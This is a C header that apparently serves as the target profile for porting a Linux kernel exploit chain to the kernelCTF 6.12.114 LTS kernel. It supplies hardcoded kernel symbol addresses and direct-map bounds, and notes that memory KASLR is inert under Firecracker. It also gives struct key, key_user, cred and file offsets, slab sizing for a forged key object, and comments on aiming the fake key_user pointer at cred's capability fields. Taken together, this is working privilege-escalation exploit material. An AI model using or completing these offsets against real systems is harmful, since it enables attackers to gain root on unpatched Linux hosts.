#ifndef K2_TARGET_LTS_6_12_114_H
#define K2_TARGET_LTS_6_12_114_H

#include <stdint.h>

/*
 * Draft target profile for kernelCTF lts-6.12.114 (and the Firecracker
 * rebuild used for reproduction -- the key symbols did not move).
 *
 * Derived from pahole on the official kernelCTF vmlinux and from /proc/slabinfo
 * / direct-map symbols in a running 6.12.114 guest.  This header is the
 * mechanical part of the full-chain port; it has NOT been exercised by the
 * complete chain yet.  Compare with upstream target_hardened.h (7.2-rc5).
 */

#define H_TEXT_LINK                    UINT64_C(0xffffffff81000000)
#define H_KEY_TYPE_KEYRING_LINK        UINT64_C(0xffffffff846f8620)
#define H_KEY_TYPE_USER_LINK           UINT64_C(0xffffffff846f8de0)
#define H_DEFAULT_DOMAIN_TAG_LINK      UINT64_C(0xffffffff846f8590)

/* 4-level paging on this config: page_offset_base = 0xffff888000000000,
 * vmalloc_base = 0xffffc90000000000 (memory KASLR is inert under
 * Firecracker because KASLR_FLAG is never set). */
#define H_SLAB_BASE                    UINT64_C(0xffff888000000000)
#define H_SLAB_DATA_BASE               UINT64_C(0xffff888000000000)
#define H_SLAB_END                     UINT64_C(0xffffc90000000000)

/* struct key (size 0xd8 = 216; upstream 7.2 was 0xd0) */
#define H_KEY_USAGE                    0x00
#define H_KEY_USER                     0x48
#define H_KEY_EXPIRY                   0x58
#define H_KEY_LAST_USED                0x60
#define H_KEY_UID                      0x68
#define H_KEY_GID                      0x6c
#define H_KEY_PERM                     0x70
#define H_KEY_QUOTALEN                 0x74
#define H_KEY_DATALEN                  0x76
#define H_KEY_STATE                    0x78
#define H_KEY_FLAGS                    0x80
#define H_KEY_HASH                     0x88
#define H_KEY_X                        0x90
#define H_KEY_TYPE                     0x98
#define H_KEY_DOMAIN_TAG               0xa0
#define H_KEY_DESCRIPTION              0xa8
#define H_KEY_PAYLOAD0                 0xb0
#define H_KEY_KEYS_ROOT                0xc0
#define H_KEY_SIZE                     0xd8

/* struct key_user (upstream 7.2: lock 0x30, qnkeys 0x44, qnbytes 0x48) */
#define H_KEY_USER_LOCK                0x38
#define H_KEY_USER_QNKEYS              0x4c
#define H_KEY_USER_QNBYTES             0x50

/* struct cred is unchanged relative to 7.2 in the fields we touch */
#define H_CRED_SECUREBITS              0x28
#define H_CRED_CAP_PERMITTED           0x38
#define H_CRED_CAP_EFFECTIVE           0x40

/* fake->user must be qnbytes - cap_effective = 0x50 - 0x40 below cred.
 * build_direct_fake() currently hardcodes "cred - 8"; the port needs
 * "cred - 0x10" (and the _Static_asserts updated). */
#define H_KEY_USER_TO_CRED_DELTA       0x10

/* user_key_payload: 24-byte header, 0xd8-byte fake -> 240-byte request,
 * still kmalloc-256 (object_size 256, 16 objects/order-0 slab). */
#define H_USER_PAYLOAD_HEADER          24
#define H_DIRECT_FAKE_BYTES            H_KEY_SIZE
#define H_USER_PAYLOAD_REQUEST         (H_USER_PAYLOAD_HEADER + H_DIRECT_FAKE_BYTES)
#define H_USER_PAYLOAD_BUCKET          256
/* kmalloc-256 SLUB freepointer offset: upstream assumes 128; verify on the
 * target (the public AF_ALG control passing is not proof of this offset). */
#define H_USER_PAYLOAD_FREEPTR         128
#define H_USER_PAYLOAD_OBJECTS_PER_SLAB 16

/* struct file (size 184; filp slab stride 192, 21 objects/order-0 slab) */
#define H_FILE_SIZE                    184
#define H_FILE_STRIDE                  192
#define H_FILE_CRED                    56
#define H_FILE_FREEPTR                 152
#define H_FILES_PER_ORDER0_SLAB        21

#define H_FAKE_MARKER_SENTINEL         UINT64_C(0x6b326d61726b6572)

#define H_KEY_FLAG_IN_QUOTA            2
#define H_KEY_FLAG_USER_ALIVE          10
#define H_KEY_OTH_SEARCH               0x08
#define H_KEY_OTH_LINK                 0x10

#endif
